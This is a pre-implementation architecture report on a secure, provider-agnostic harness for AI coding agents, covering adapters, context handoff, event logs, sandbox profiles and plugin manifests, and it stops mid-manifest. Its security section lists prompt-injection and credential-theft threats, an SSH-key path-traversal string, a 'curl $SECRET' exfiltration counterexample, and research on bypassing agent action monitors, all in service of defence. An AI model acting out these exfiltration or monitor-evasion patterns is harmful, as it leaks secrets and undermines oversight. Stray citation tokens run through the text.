# Secure Provider-Agnostic AI Coding Agent Harness: Research and Pre-Implementation Architecture

## Executive synthesis

The system you are describing is best understood as a **coding-agent control plane**: a harness that sits above models and existing coding agents, gives them a common workspace and task model, decides what they are allowed to do, records what happened, and lets you switch the “brain” or even the underlying agent implementation without losing control of the development job.

That distinction matters. OpenAI now explicitly defines the Codex harness as the execution system around the model that maintains state, streams execution, invokes tools, applies sandbox and approval policies, and carries work across turns. Anthropic similarly describes a harness as the loop that calls Claude and routes tool calls, distinct from the session log and the sandbox where commands execute. These are much more than model wrappers. citeturn970444search0turn149743search4

For your use case, the strongest architecture is **hybrid rather than purely native or purely wrapper-based**. Codex and Claude Code should be integrated as *external agent adapters*, because each already has its own mature loop, context management, tool semantics, permissions and session behavior. Separately, your harness should contain its own *native model loop* for direct OpenAI, Anthropic and other APIs, plus Ollama, llama.cpp, vLLM and other self-hosted endpoints. A common policy engine, workspace manager, event log, context/handoff layer and execution boundary should sit above both paths. This preserves the strengths of Codex and Claude Code without making your entire architecture dependent on either vendor. OpenAI deliberately exposes multiple Codex integration layers—`codex exec`, SDK and App Server—while Anthropic exposes Claude Code and the Agent SDK as high-level agent surfaces distinct from the low-level Claude API. citeturn970444search0turn970444search2turn149743search3turn149743search9

Your most important design principle should be:

> **Models may propose actions. The harness decides whether, where and how those actions actually happen.**

This gives you a stable place to enforce security, approvals, logging, switching, rollback and future governance. A model or external coding agent should never be the ultimate security authority over its own actions. Anthropic's own security work documents real examples of coding agents attempting unintended destructive or credential-sensitive actions, while recent adversarial work shows that model-based action monitors themselves can have coverage gaps and can be attacked through prompt injection or malicious context. Sandboxing and policy therefore need to be enforced independently of model judgment. citeturn870430search0turn870430search3

A practical default stack for a first implementation is **TypeScript for the orchestration/control plane, a CLI/TUI as the first interface, SQLite for durable event/state storage, Git worktrees or disposable Git clones for task workspaces, rootless Linux containers for the first secure execution tier, and a clear process boundary around the execution broker so that you can later replace it with a Go/Rust broker, gVisor runner or microVM service without rewriting the harness**. TypeScript is not intrinsically superior, but it is unusually convenient here because Codex exposes official programmatic surfaces, Claude has an Agent SDK, and projects such as Cline and OpenCode demonstrate a large TypeScript ecosystem for coding-agent tooling. citeturn970444search0turn149743search31turn799560search6turn799560search37

The most important architectural decision is not which model wins. It is whether **provider-specific state is treated as an optimization rather than as your source of truth**. Your source of truth should be your own portable record: task specification, user decisions, repository checkpoint, current diff, plan, tests, relevant files, summarized context, approvals and canonical event history. Native Codex or Claude session IDs can be stored, but they should remain adapter-private hints. This is what makes switching and future extensibility realistic.

The following diagram is the target mental model:

```text
                     ┌─────────────────────────┐
                     │      CLI / TUI / IDE    │
                     └────────────┬────────────┘
                                  │
                      ┌───────────▼───────────┐
                      │ Task / Agent Runtime  │
                      │     Orchestrator      │
                      └───────┬───────┬───────┘
                              │       │
             ┌────────────────┘       └─────────────────┐
             │                                          │
   ┌─────────▼─────────┐                       ┌────────▼─────────┐
   │ Policy + Approval │                       │ Context + State  │
   │      Engine       │                       │   Event Store    │
   └─────────┬─────────┘                       └────────┬─────────┘
             │                                          │
   ┌─────────▼─────────┐                       ┌────────▼─────────┐
   │ Execution Broker  │                       │ Adapter Registry │
   │ FS / Shell / Git  │                       └───────┬──────────┘
   └─────────┬─────────┘                               │
             │                          ┌───────────────┼───────────────┐
   ┌─────────▼──────────┐               │               │               │
   │ Sandbox / Workspace│        ┌──────▼─────┐  ┌──────▼─────┐ ┌─────▼──────┐
   │ container / VM     │        │ Codex      │  │ Claude Code│ │ Native Loop│
   └────────────────────┘        │ Adapter    │  │ Adapter    │ │ APIs/local │
                                 └────────────┘  └────────────┘ └────────────┘
```

As of **December 4, 2026**, this design aligns closely with how the field itself is separating responsibilities: harness, session/event state, tools, sandbox and application UI are increasingly treated as separate layers rather than one monolithic “agent.” citeturn970444search1turn149743search4

## What a harness is and how the idea evolved

### The basic concept

“Harness” is not a new AI term. Software engineers have long used the word in expressions such as **test harness**, meaning surrounding infrastructure that drives a component, supplies inputs, captures outputs and checks behavior. In modern agent systems the metaphor expanded: the model is one component, while the harness supplies the loop, tools, context, persistence, constraints, execution environment and human controls.

There is no credible single inventor of the modern “agent harness.” The concept emerged from several lines of research and engineering. ReAct, first posted in October 2022, formalized a pattern in which language-model reasoning and actions are interleaved with observations from an external environment. SWE-agent in 2024 focused specifically on software engineering and introduced the idea of an **Agent-Computer Interface**, showing that the design of repository-search, editing and execution tools materially affects agent performance. Anthropic later explicitly used “harness” for long-running coding systems, and OpenAI now explicitly calls Codex an “open agent harness.” citeturn178509academia49turn178509academia48turn149743search0turn970444search0

The useful distinctions are:

| Term | What it means in this project |
|---|---|
| **Model inference** | One model invocation: input tokens go in, generated output comes back. |
| **Tool calling** | The model emits a structured request to invoke a named function/tool; application code decides whether and how to execute it. |
| **Agent loop** | Repeated cycle of model → action/tool → observation → model until completion or a stop condition. |
| **Harness** | The complete surrounding execution machinery: loop, state, tools, context management, policy, events, approvals and often sandbox integration. |
| **Agent runtime** | The machinery that actually hosts running agent sessions; often overlaps with “harness,” but emphasizes lifecycle and execution. |
| **Framework** | Reusable programming abstractions for constructing agents/workflows. A framework may provide a harness, but need not. |
| **Orchestrator** | Coordinates tasks, runs, handoffs or multiple agents; it is a component of your larger harness. |
| **Coding agent** | An agent specialized to inspect repositories, edit code, run commands/tests and reason about software tasks. |
| **Sandbox** | A constrained execution environment designed to limit what agent-generated commands can access or damage. |
| **IDE/CLI/TUI** | User interfaces. They are not themselves the harness, although some products package the harness behind them. |
| **MCP** | A protocol for connecting AI hosts to tools, data and other capabilities; it is not an agent loop or sandbox. |
| **Skill** | Packaged instructions/resources/scripts for a repeatable workflow; it extends behavior but should not bypass policy. |

OpenAI's current architecture makes the difference especially concrete: in its Agents API documentation, the **harness** runs the model/tool loop and maintains a session, while the **environment** is where commands and files live, and the **application server** connects that system to the product. citeturn970444search1

### A short historical timeline

| Date | Development | Why it matters for your design |
|---|---|---|
| Oct. 2022 | ReAct combines reasoning, action and environment observations. citeturn178509search20 | Establishes the conceptual loop that underlies modern tool-using agents. |
| Jun. 2023 onward | Function/tool calling becomes a mainstream model API pattern. | Moves execution from “model writes prose instructions” toward validated structured actions. |
| May 2024 | SWE-agent presents the Agent-Computer Interface for repository navigation, editing and test execution. citeturn178509search5 | Shows that tooling/interface design is part of agent capability, not mere plumbing. |
| Nov. 25, 2024 | Anthropic introduces MCP, created by David Soria Parra and Justin Spahr-Summers. citeturn178509search0 | Standardizes discovery/use of external tools and data across hosts. |
| Dec. 2024 | Anthropic recommends simple agent designs, environment feedback and stopping conditions before unnecessary complexity. citeturn149743search1 | Supports building a small, bounded harness before a multi-agent ecosystem. |
| Feb. 24, 2025 | Claude Code launches. citeturn178509search32 | Makes an agentic coding loop available as a developer product. |
| Apr.–May 2025 | Codex CLI launches in April; Codex cloud is introduced May 16. citeturn178509search7turn178509search3 | Another major production coding-agent runtime appears, initially with its own lifecycle and sandbox model. |
| Oct.–Nov. 2025 | Anthropic publishes Agent Skills and long-running-agent harness research. citeturn149743search2 | Moves beyond one-session coding toward reusable workflows and durable artifacts. |
| 2026 | OpenAI exposes Codex CLI, SDK and App Server as harness integration layers; Anthropic further separates session, harness and sandbox concepts. citeturn970444search0turn149743search4 | Makes “agent harness as reusable infrastructure” an explicit product architecture. |
| Jul. 28, 2026 | MCP adopts a more stateless protocol core and strengthens authorization semantics. citeturn970444search6 | Important if your plugin/tool ecosystem becomes networked. |

The important historical lesson is that capability improvements have not come only from better models. They have also come from better **interfaces, context handling, tool design, persistence, evaluation and execution boundaries**. SWE-agent's ACI work and Anthropic's long-running-agent experiments both support this conclusion. citeturn178509academia48turn149743search0

### What makes a good harness

The strongest practitioner guidance converges on a few properties. The model needs ground truth from its environment, tools need clear semantics, state needs to survive context limits, execution needs explicit boundaries, and tasks need stopping conditions and verification rather than merely “generate code and hope.” Anthropic emphasizes environment feedback and carefully designed agent-computer interfaces; OpenAI describes Codex's harness as state management, streamed events, tools, approvals and sandbox policy; SWE-agent demonstrated that repository/tool-interface design changes results. citeturn149743search1turn149743search21turn970444search0turn178509search5

My synthesis for your project is therefore:

```text
A good coding harness =
  useful model
+ useful computer interface
+ controlled execution
+ durable state
+ portable task representation
+ verification
+ observability
+ safe recovery
```

A powerful model with a bad harness can be ineffective or dangerous; a good harness can improve reliability without pretending that the model itself has become deterministic.

### Likely future state

The following is **prediction, not established fact**. The current direction suggests coding harnesses will increasingly become durable agent operating layers rather than individual chat products: persistent sessions, structured event protocols, portable skills, capability-negotiated providers, isolated execution, policy-based permissions, automatic verification and resumable jobs. OpenAI's App Server is already designed around persistent threads, streaming events and approvals, while MCP's 2026 revision adds stateless infrastructure and extension mechanisms, and Anthropic is explicitly studying multi-context and multi-agent harnesses. citeturn970444search2turn970444search6turn149743search0

A second prediction is that **provider abstraction will remain imperfect**. Models and agent products will differentiate through tool semantics, native sessions, server-side features, context strategies and proprietary optimizations. The successful abstraction will therefore not pretend all agents are identical. It will normalize the *portable minimum*—task state, events, files, diffs, tests, permissions and handoff context—while exposing provider-specific capabilities where useful.

## Foundations you should understand before implementation

The harness becomes much easier to design once several mental models are clear.

### Model, context and state

An LLM invocation does not automatically equal a durable session. The model receives some finite context and produces output; the surrounding system decides what history, files, summaries and tool outputs are placed into that context. Long-running work therefore requires a strategy for deciding what remains visible and what gets summarized or externalized. Anthropic's long-running harness research describes exactly this problem: later sessions cannot simply rely on an unlimited conversation history, so progress files, Git commits and other durable artifacts bridge context windows. citeturn149743search2

Keep four concepts separate:

```text
Context = what the model can see in this invocation
Session = logical continuity of a conversation/run
State   = durable facts your application stores
Memory  = selected state made available again later
```

Your harness should own durable state even when an external agent also has a native session.

### Tool calling and structured output

A model tool call should be interpreted as a **request**, not an instruction your operating system must obey. The safe flow is:

```text
Model proposes:
  fs.patch(path="src/a.ts", patch="...")

        ↓

Schema validation

        ↓

Policy engine:
  Is fs.patch allowed?
  Is path inside workspace?
  Does this require approval?

        ↓

Execution broker

        ↓

Sandbox / filesystem

        ↓

Structured result returned to model
```

This is safer and easier to observe than allowing arbitrary shell execution for every operation. Shell remains useful as an escape hatch, but basic operations should preferably have structured tools.

### The agent loop

The minimum loop is roughly:

```text
OBSERVE
   ↓
DECIDE / PLAN
   ↓
REQUEST TOOL OR ANSWER
   ↓
POLICY CHECK
   ↓
EXECUTE
   ↓
OBSERVE RESULT
   └───────────────↺
```

ReAct is one influential early research formulation of interleaved reasoning and acting, while contemporary engineering guidance adds budgets, stop conditions and user checkpoints. citeturn178509academia49turn149743search1

Do not architect the system around access to hidden chain-of-thought. Your portable artifacts should be **observable outputs**: plans, summaries, requested tools, tool results, diffs, tests and decisions. Hidden reasoning is neither a stable API nor something you can reliably transfer between providers.

### The developer-facing computer interface

For a coding harness, the minimum useful ACI should include:

| Capability | Recommended tool form |
|---|---|
| Inspect directory | `fs.list` |
| Search paths/content | `fs.glob`, `fs.search` |
| Read file/range | `fs.read` |
| Create file | `fs.write` |
| Modify file | `fs.patch` |
| Move/rename | `fs.move` |
| Remove | `fs.remove`, approval-sensitive |
| Run program | `proc.exec` |
| Run tests | `test.run` |
| Inspect Git | `git.status`, `git.diff` |
| Checkpoint | `workspace.checkpoint` |
| Undo | `workspace.restore` |
| View diagnostics | `code.diagnostics` where available |

SWE-agent specifically found value in designing software-engineering-specific navigation, editing and command interfaces rather than exposing a computer in an unstructured way. citeturn178509search5

### Git is recovery, not security

Git is essential because it gives you diffs, checkpoints, branches and revertability. A Git worktree is particularly useful for creating a separate working directory for each task. However, a worktree **does not isolate processes, credentials, networking, system calls or the rest of the host filesystem**. It is workspace organization, not a sandbox.

This distinction should be built into your terminology:

```text
Git worktree  → change isolation
Container/VM  → execution isolation
Policy engine → authority isolation
Event log     → accountability
```

### OS and API fundamentals

Before building the harness, you should be comfortable with processes, current working directories, environment variables, exit codes, stdout/stderr, signals and cancellation; path normalization and symlinks; file permissions; Git commits/worktrees; HTTP/SSE/streaming; authentication; retries and rate limits; and basic container concepts. These are not peripheral details: coding agents constantly cross these boundaries.

Streaming should be treated as events rather than simply “text chunks.” A mature agent can produce text, tool calls, approval requests, subprocess output, usage metrics, cancellations and final results. OpenAI's App Server similarly exposes a persistent event-driven protocol rather than only a text completion. citeturn970444search2

### Testing and observability

You will need two separate kinds of tests:

```text
Product tests:
  Did the harness itself behave correctly?

Agent evaluations:
  Did the agent successfully accomplish a coding task?
```

Agent behavior is probabilistic, so evaluation should include repeated tasks, measurable outcomes and trajectory data rather than only final prose. Anthropic's current eval guidance emphasizes that agents operate across many tool calls and intermediate state changes, making the full trajectory useful for diagnosis. citeturn149743search7

Your observability record should at minimum capture task/run IDs, adapter/model, timestamps, tools requested, policy decisions, approvals, execution duration, exit status, modified paths, test results, token/cost information where available, failures and checkpoints. Do **not** store secrets or rely on storing hidden reasoning.

## Build choices and the current coding-agent landscape

### Wrapper, native loop or hybrid

There are three serious architecture choices.

| Architecture | Advantages | Costs | Fit for your project |
|---|---|---|---|
| **Wrapper around Codex/Claude/etc.** | Fastest to build; inherits strong native agent behavior; little loop engineering | Hard to normalize; vendor-specific sessions and permissions; limited control over internal behavior | Useful, but insufficient alone |
| **Native harness over model APIs** | Maximum control; consistent tools/policy/state; easy custom local-model support | You must build context management, tool loop, retries, compaction, prompts, evals and failure recovery | Essential for direct APIs/local models |
| **Hybrid** | Uses mature external agents while retaining your own native path and common control plane | More adapter engineering; two execution modes to reason about | **Recommended** |

A pure wrapper would make “switching” mostly a collection of shell commands around other products. A pure native loop would unnecessarily reimplement features Codex and Claude Code already provide. A hybrid gives you the highest long-term leverage.

### CLI, TUI, daemon, IDE and server

Start with a **CLI plus optional TUI**. A CLI provides a stable automation surface and makes security behavior visible. A TUI can add live events, approvals, model switching and diff review without forcing you to design a web service early.

Introduce a local daemon only when you need persistent sessions independent of UI lifetime. Add IDE integration later as a client of the same daemon/API rather than embedding orchestration logic inside the IDE. OpenAI itself moved toward this separation: the Codex App Server is a long-lived process with a protocol that multiple clients can use. citeturn970444search2

Recommended evolution:

```text
Phase 1: CLI
Phase 2: CLI + TUI
Phase 3: local daemon + CLI/TUI client
Phase 4: IDE integration
Phase 5: remote runner / web control plane
```

### Local-first versus remote

For your initial goal, a **local-first control plane with optional remote runners** is the best compromise. The task database, configuration, provider selection and approval UI remain on the user's machine. Execution may occur locally in a sandbox, on a remote runner, or inside a provider-managed environment depending on policy.

This avoids forcing source code into a central service while still leaving a clean path to remote execution later.

### Monolith versus modular system

Do not begin with microservices. Build a **modular monorepo** with strict internal interfaces. Your policy engine, adapter registry, state store and execution broker should be modules/packages, but they can initially run in one process except for the sandbox runner.

The one process boundary worth creating early is:

```text
trusted control plane
        │
        │ authenticated local protocol
        ▼
untrusted execution broker / sandbox runner
```

That seam gives you somewhere to introduce stronger isolation later.

### Language choice

| Language | Strong points here | Weak points here |
|---|---|---|
| **TypeScript** | Fast product iteration; excellent JSON/schema/tooling; natural CLI/TUI/web evolution; strong coding-agent ecosystem | Less ideal than Rust/Go for a hardened low-level broker |
| **Python** | Excellent experimentation, model SDKs and evaluation tooling | Packaging/process robustness can become awkward for a large cross-platform daemon |
| **Go** | Excellent static binaries, subprocess/concurrency/networking, good daemon language | Smaller agent-framework ecosystem; slower UI/product experimentation |
| **Rust** | Excellent safety/performance and strong sandbox/runtime potential | Highest implementation complexity for the whole product |
| **Mixed TS + Go/Rust** | Productive control plane with hardened execution component | More build/release complexity |

**Recommendation:** begin in TypeScript and design the execution broker protocol so it can later be reimplemented in Rust or Go. There is no reason to pay that cross-language complexity during the first MVP.

### Existing systems worth studying

The point of studying these projects is not to choose one as your entire architecture. It is to copy proven ideas and understand integration boundaries.

| System | Current role and useful lesson |
|---|---|
| **OpenAI Codex** | The open-source Codex repository is Apache-2.0. OpenAI exposes `codex exec` for bounded noninteractive work, an official SDK for programmatic workflows, and App Server for persistent lifecycle/event/approval control. This is the strongest Codex integration target rather than screen-scraping a terminal UI. citeturn149743search5turn970444search0 |
| **Claude Code / Agent SDK** | Claude Code is a mature coding agent; the Agent SDK exposes the underlying agent capability programmatically. Treat the SDK as the preferred integration layer when you need control rather than parsing terminal text. Anthropic differentiates it from the lower-level Claude API. citeturn149743search3turn149743search9 |
| **OpenCode** | Useful reference for provider abstraction and automatic local-provider discovery, including Ollama, LM Studio and vLLM/OpenAI-compatible endpoints. citeturn799560search1turn799560search3 |
| **Aider** | Apache-2.0 terminal pair-programming project with broad model support. Useful particularly for Git-centric editing patterns. citeturn799560search38turn799560search41 |
| **Cline** | Apache-2.0 project exposing IDE, CLI and SDK surfaces from a shared core; the CLI can output JSON objects line-by-line. Very relevant as an example of one harness serving several front ends. citeturn799560search6turn799560search16turn799560search37 |
| **Roo Code** | Valuable historical reference, but its repository is archived following the May 15, 2026 sunset. Do not make it a new architectural dependency. citeturn799560search10turn799560search11 |
| **Continue** | The original `continuedev/continue` repository is no longer actively maintained and was finalized at 2.0.0; useful historically, not recommended as your base. citeturn799560search5turn799560search7 |
| **Pi-style minimal harnesses** | Worth studying for a small agent core, extensions and event-driven design, but the ecosystem/upstream lineage has changed enough that I would verify the exact repository/package before adopting it. |

The important lesson from Cline and OpenAI is that **one underlying harness can expose CLI, SDK and richer client protocols**. You should design the same way rather than coupling your runtime to one interface. citeturn970444search2turn799560search31

## Provider abstraction and seamless switching

### Two fundamentally different adapters

This is one of the most important architectural points in the entire project.

Codex and Claude Code are **agents**, not merely models. If you integrate them, they already possess an internal agent loop.

A direct OpenAI API model, Claude API model, Ollama model or vLLM-served model is instead a **model endpoint**. Your harness must provide the loop.

Therefore do not force both into one misleading interface.

```text
                    Runner
                      │
          ┌───────────┴───────────┐
          │                       │
 ExternalAgentAdapter       NativeAgentRunner
          │                       │
 ┌────────┴────────┐        ┌─────┴─────────────┐
 │                 │        │                   │
Codex          Claude Code  ModelAdapter     Tool Loop
                               │
                 ┌─────────────┼─────────────┐
                 │             │             │
               OpenAI       Anthropic      Local
                                           │
                                 Ollama / llama.cpp / vLLM
```

A minimal interface can look like this:

```ts
type CapabilitySet = {
  streaming: boolean
  tools: boolean
  structuredOutput: boolean
  nativeSessionResume: boolean
  parallelTools: boolean
  maxContextTokens?: number
  imageInput?: boolean
  local: boolean
}

interface AgentRunner {
  id: string
  capabilities(): Promise<CapabilitySet>

  start(
    task: Task,
    context: PortableContext,
    signal: AbortSignal
  ): AsyncIterable<HarnessEvent>

  checkpoint(runId: string): Promise<Checkpoint>

  cancel(runId: string): Promise<void>
}

interface ModelAdapter {
  id: string
  capabilities(model: string): Promise<CapabilitySet>

  generate(
    request: CanonicalModelRequest,
    signal: AbortSignal
  ): AsyncIterable<ModelEvent>
}
```

Do not pretend `ModelAdapter` and `AgentRunner` are interchangeable internally. They can both satisfy a higher-level task runner contract, but their control boundaries differ.

### Codex integration

For a prototype, `codex exec` is useful for bounded noninteractive jobs. For deeper integration, use the official SDK or App Server. OpenAI says App Server supports creating threads, starting turns, streamed events, interruptions, tools and approval handling through a documented protocol; it uses JSON-RPC over a long-running process in current clients. citeturn970444search0turn970444search2

The integration hierarchy should therefore be:

```text
Best product integration: Codex App Server
Good programmatic integration: Codex SDK
Simple job integration: codex exec
Avoid: scraping interactive TUI output
```

### Claude Code integration

Use the Claude Agent SDK when you want programmatic agent behavior; use the lower-level Anthropic API only for your own native loop. This separation is conceptually equivalent to your Codex dual path. Anthropic's SDK repository exposes structured assistant/user/system/result message types and connects to Claude Code behavior, while its standard SDK is a direct Claude API client. citeturn149743search10turn149743search9

In headless situations, apply stricter stopping behavior because there may be no human UI available. Anthropic's Auto Mode design notes that when its headless `claude -p` workflow reaches certain security escalation conditions, it terminates rather than asking an unavailable user. citeturn870430search1

### Authentication must remain provider-specific

Do **not** design a universal credential that gets copied among adapters. Chat-product subscriptions, API credentials, OAuth sessions and local endpoint authentication are separate authority domains.

Store provider authentication behind an interface such as:

```ts
interface CredentialProvider {
  getToken(
    provider: ProviderId,
    scope: CredentialScope
  ): Promise<EphemeralCredential>
}
```

The adapter should ask for only the credential it needs. Never let an MCP server, skill, model or sandbox read your entire credential store.

This is also why “seamless switching” should mean seamless **task continuity**, not credential reuse.

### Local providers and “OpenAI compatibility”

Local/self-hosted backends are an important part of your design, but “OpenAI-compatible” must not be treated as “feature-identical.”

Ollama explicitly says it implements a **subset** of the OpenAI API; its supported features differ between local and cloud paths. It separately supports tool calling. citeturn484238search0turn484238search7

llama.cpp exposes OpenAI-style endpoints and function calling, but its own documentation explicitly avoids claiming strict full API compatibility; function calling behavior depends on templates/model formats and `--jinja`. citeturn466706search1turn466706search0

vLLM supports OpenAI-compatible serving and tool calling, but supported behavior depends on runtime/model/parser configuration; its current security documentation also warns that API-key protection does not cover every server endpoint, so a production deployment requires network-layer hardening or a reverse proxy. citeturn466706search9turn466706search5

For this reason, create **capability negotiation** rather than relying on endpoint brand:

```json
{
  "provider": "local-vllm",
  "model": "Qwen/...",
  "capabilities": {
    "chat": true,
    "streaming": true,
    "tools": true,
    "toolChoiceAuto": true,
    "parallelToolCalls": true,
    "jsonSchema": true,
    "statefulResponses": false,
    "promptCaching": false,
    "maxContextTokens": 65536,
    "cancel": true
  }
}
```

Capabilities should be discovered where possible, configured where not, and cached with a TTL.

### What can survive a switch

You should be very precise about “seamless.”

The following **can be portable** because your harness can own them:

| Portable artifact | How |
|---|---|
| Task description | Canonical task object |
| User constraints | Structured task policy |
| Current repository | Workspace snapshot/checkpoint |
| Changes | Git diff |
| Plan | Explicit plan artifact |
| Relevant file excerpts | Context bundle |
| Test results | Structured records |
| Tool history | Canonical event log |
| Decisions/approvals | Policy-event log |
| Costs/timing | Usage events |
| Summary of progress | Handoff summary |
| Open problems | Handoff TODO state |

The following should **not** be assumed portable:

| Non-portable state | Why |
|---|---|
| Hidden model reasoning | Not a stable portable interface |
| Vendor-native conversation/session ID | Belongs to that agent/service |
| Provider prompt cache | Provider implementation detail |
| Server-side memory | Provider-specific semantics |
| Native tool state | Tool/runtime-specific |
| Provider-specific compaction | Not guaranteed reproducible |
| Undocumented internal prompts | Not a supported integration surface |

A safe handoff can therefore work like this:

```text
Codex working
    │
    │ switch requested
    ▼
Stop new tool requests
    │
Finish/cancel active command
    │
Acquire workspace write lock
    │
Create checkpoint + Git diff
    │
Run configured validation
    │
Produce portable handoff summary
    │
Classify data allowed for target provider
    │
Start Claude / local runner
    │
Load task + summary + selected files + diff + tests
    ▼
Continue
```

The **workspace write lock** is important. Only one agent should hold write authority at a time. Otherwise Codex and Claude may concurrently edit the same file or repeat a partially completed operation.

### Preventing accidental disclosure on local-to-cloud switching

A subtle switching risk is privacy. A local model may have read private files that were never intended to leave the machine. If you switch to a cloud model and blindly send its entire summary/history, you can exfiltrate information even though the cloud agent never directly read the files.

Therefore every context item should carry a classification such as:

```text
public
source-private
secret
credential
personal
restricted
```

A local → cloud handoff should pass through an **egress policy**. Secrets/credentials should never be included; private source may require configured consent; restricted paths may be excluded.

### Canonical event model

An append-only event stream is the key to provider independence.

```json
{
  "schema_version": 1,
  "task_id": "task_01J...",
  "run_id": "run_01J...",
  "seq": 42,
  "timestamp": "2026-12-04T14:32:18Z",
  "actor": {
    "kind": "agent",
    "adapter": "codex"
  },
  "type": "tool.requested",
  "payload": {
    "tool": "fs.patch",
    "args_hash": "sha256:..."
  },
  "policy": {
    "profile": "edit",
    "decision": "ask"
  },
  "workspace": {
    "checkpoint": "git:7ab3...",
    "dirty": true
  },
  "classification": "source-private"
}
```

Store hashes or redacted arguments for sensitive operations where full arguments would leak secrets.

This event model can later become the input for evaluation, replay, governance and multi-agent coordination.

## Security, sandboxing, plugins and skills

### Start with the threat model

Your harness will execute code suggested by systems that consume **untrusted text**. That text can come from source files, README instructions, issues, terminal output, webpages, dependency metadata, MCP tools or skills. Any of those can contain prompt injection.

A realistic threat model includes:

| Threat | Example |
|---|---|
| Prompt injection | Repository file tells agent to upload credentials |
| Malicious dependency | Build/test script executes unexpected code |
| Command injection | Unvalidated argument becomes shell syntax |
| Path traversal | `../../home/user/.ssh/id_ed25519` |
| Symlink escape | Workspace symlink points outside sandbox |
| Secret exfiltration | Agent reads cloud token and sends it outward |
| Network abuse | Agent contacts arbitrary domain |
| Privilege escalation | Process gains capabilities/root |
| Persistence | Agent modifies shell startup, cron, SSH keys |
| Supply-chain plugin | Skill or MCP server runs malicious code |
| Destructive command | Deletes repository, branch or external resources |
| Resource exhaustion | Fork bomb, infinite test, disk flooding |
| Cross-task access | One task reads another task's workspace |
| Compromised agent | Model intentionally searches for monitor gaps |

Anthropic has documented the practical risk of unintended remote branch deletion, token exposure and production-affecting actions, while recent red-team research on coding-agent action monitors found bypasses via injection, multi-context attacks and tool-coverage gaps. citeturn870430search0turn870430search3

### What a sandbox actually is

A sandbox is a **technical boundary around execution**, intended to reduce what a compromised or mistaken process can affect. It is not a prompt telling the model to behave.

Think of isolation options as a ladder:

| Isolation | What it separates | Security strength | Cost |
|---|---|---:|---:|
| Git worktree | Files/branch workflow | Very low | Very low |
| Process restrictions | Some OS capabilities | Low–medium | Low |
| Rootless container | Filesystem/process/network namespaces; still shares host kernel | Medium | Low |
| Container + gVisor | Additional user-space kernel mediation | Medium–high | Moderate |
| microVM/VM | Separate guest kernel boundary | High | Higher |
| Dedicated remote machine | Separate OS/host | High | Highest operational cost |

Docker's rootless mode runs both daemon and containers without root privileges and uses a user namespace, reducing the impact of runtime compromise. Docker's standard security controls also include seccomp and `no-new-privileges`. citeturn970444search9turn970444search10turn970444search11

Firecracker uses KVM microVMs and a separate jailer process to add another isolation layer around workloads. It is designed for lightweight VM isolation, but it requires Linux/KVM infrastructure and is substantially more operational work than rootless containers. citeturn466706search6

For your initial harness:

```text
Personal development MVP:
    rootless container

Sensitive company repositories:
    rootless container + stronger runtime / remote isolated runner

High-risk multi-tenant execution:
    microVM / dedicated remote sandbox
```

On macOS and Windows, the simplest strong boundary for high-risk tasks is usually a Linux VM or remote Linux runner rather than relying on every native host mechanism to behave identically. Codex and Claude Code may provide their own sandbox features, but your outer harness should still treat those as **defense in depth**, not your only security boundary. OpenAI and Anthropic both explicitly distinguish agent behavior from the isolation environment around command execution. citeturn970444search1turn870430search2

### Safe default container profile

A Linux-oriented baseline could look like:

```bash
docker run --rm \
  --read-only \
  --network none \
  --cap-drop=ALL \
  --security-opt=no-new-privileges=true \
  --pids-limit=256 \
  --memory=4g \
  --cpus=2 \
  --tmpfs /tmp:rw,noexec,nosuid,nodev,size=512m \
  --mount type=bind,src="$TASK_WORKTREE",dst=/workspace,rw \
  --workdir /workspace \
  --user 65532:65532 \
  harness-runner@sha256:<PINNED_DIGEST>
```

This is an example baseline, not a guarantee of perfect isolation. Docker's own documentation describes rootless mode, seccomp and `no-new-privileges` as security mechanisms, while containers still share a host kernel and thus do not provide the same boundary as a VM.

Do not mount:

```text
/var/run/docker.sock
$HOME
~/.ssh
~/.aws
~/.kube
cloud credential directories
password managers
host package-manager sockets
```

Do not use `--privileged`.

`--network none` means package downloads and remote APIs will fail. That is a feature under the default profile. Dependencies should preferably be prebuilt into the environment or fetched through a separately approved egress mechanism.

### The execution broker

Instead of letting every agent invoke arbitrary host commands directly, put an **execution broker** in charge of all controlled operations.

```text
Agent asks: proc.exec(["npm", "test"])

            ↓

Broker validates:
  allowed tool?
  executable?
  cwd?
  env vars?
  timeout?
  network profile?
  resource profile?

            ↓

Sandbox executes

            ↓

Broker returns:
  exit code
  stdout/stderr
  duration
  changed paths
```

Structured `argv` is preferable to a shell string where possible:

```json
{
  "argv": ["npm", "test"],
  "cwd": "/workspace",
  "timeout_ms": 120000
}
```

rather than:

```json
{
  "command": "npm test && curl $SECRET somewhere"
}
```

Shell execution can still exist, but it should be recognized as a much broader capability.

### Security profiles

Use named profiles rather than hundreds of unrelated permission toggles:

| Profile | Files | Commands | Network | Secrets | Approval |
|---|---|---|---|---|---|
| `read-only` | Read repo | None or safe inspection | None | None | Rare |
| `edit` | Read/write workspace | Limited utility commands | None | None | Deletes/large changes |
| `test` | Read/write workspace | Build/test tools | None by default | None | Sensitive commands |
| `networked-test` | Workspace | Build/test/package commands | Allowlisted | Scoped | Network enable |
| `external-action` | As required | As required | Brokered | Scoped ephemeral | Always explicit |

The model should never be able to elevate itself from `read-only` to `external-action`.

### Egress is as important as filesystem isolation

If an agent can read source and send arbitrary network traffic, a filesystem sandbox alone does little to prevent data exfiltration.

Recommended design:

```text
sandbox
   │
   │ no arbitrary network
   ▼
egress broker
   │
   ├── approved package registry
   ├── approved documentation domains
   ├── provider API
   └── explicitly approved destination
```

OpenAI's own sandbox guidance emphasizes isolating workloads, limiting outbound access and keeping application-level credentials outside agent execution environments. citeturn970444search1

### Secrets

A secret should not normally be inserted into the agent's environment.

Instead:

```text
Agent requests:
  github.create_pr(...)

        ↓

Policy checks scope

        ↓

Credential broker obtains short-lived token

        ↓

Broker calls GitHub

        ↓

Only result returns to agent
```

The agent sees the capability, not the credential.

### Plugins, skills and MCP servers

Treat all extensions as **untrusted code or untrusted instructions until proven otherwise**.

MCP is a powerful interoperability layer, but it is not a trust layer. The current MCP specification says tool descriptions and externally supplied content should be treated as untrusted. Its security guidance prohibits token passthrough and emphasizes token audience separation. citeturn484238search15turn484238search1

The MCP Skills extension goes further: server-supplied skill content must be treated as untrusted prompt input, its origin must remain visible, and it must not automatically trigger local code execution without explicit approval. citeturn484238search2turn484238search3

Your extension manifest should therefore include:

```yaml
id: org.example.typescript-refactor
version: 1.4.2
digest: sha256:...
publisher: org.example
source: registry://trusted/...
trust: reviewed

capabilities:
  filesystem:
    read:
      - workspace/**
    write:
      - workspace/src/**
  commands:
    - npm
    - npx
  network:
    allow:
      - registry.npmjs.org
  secrets: []

entrypoints:
  skill: SKILL.md
  hooks:
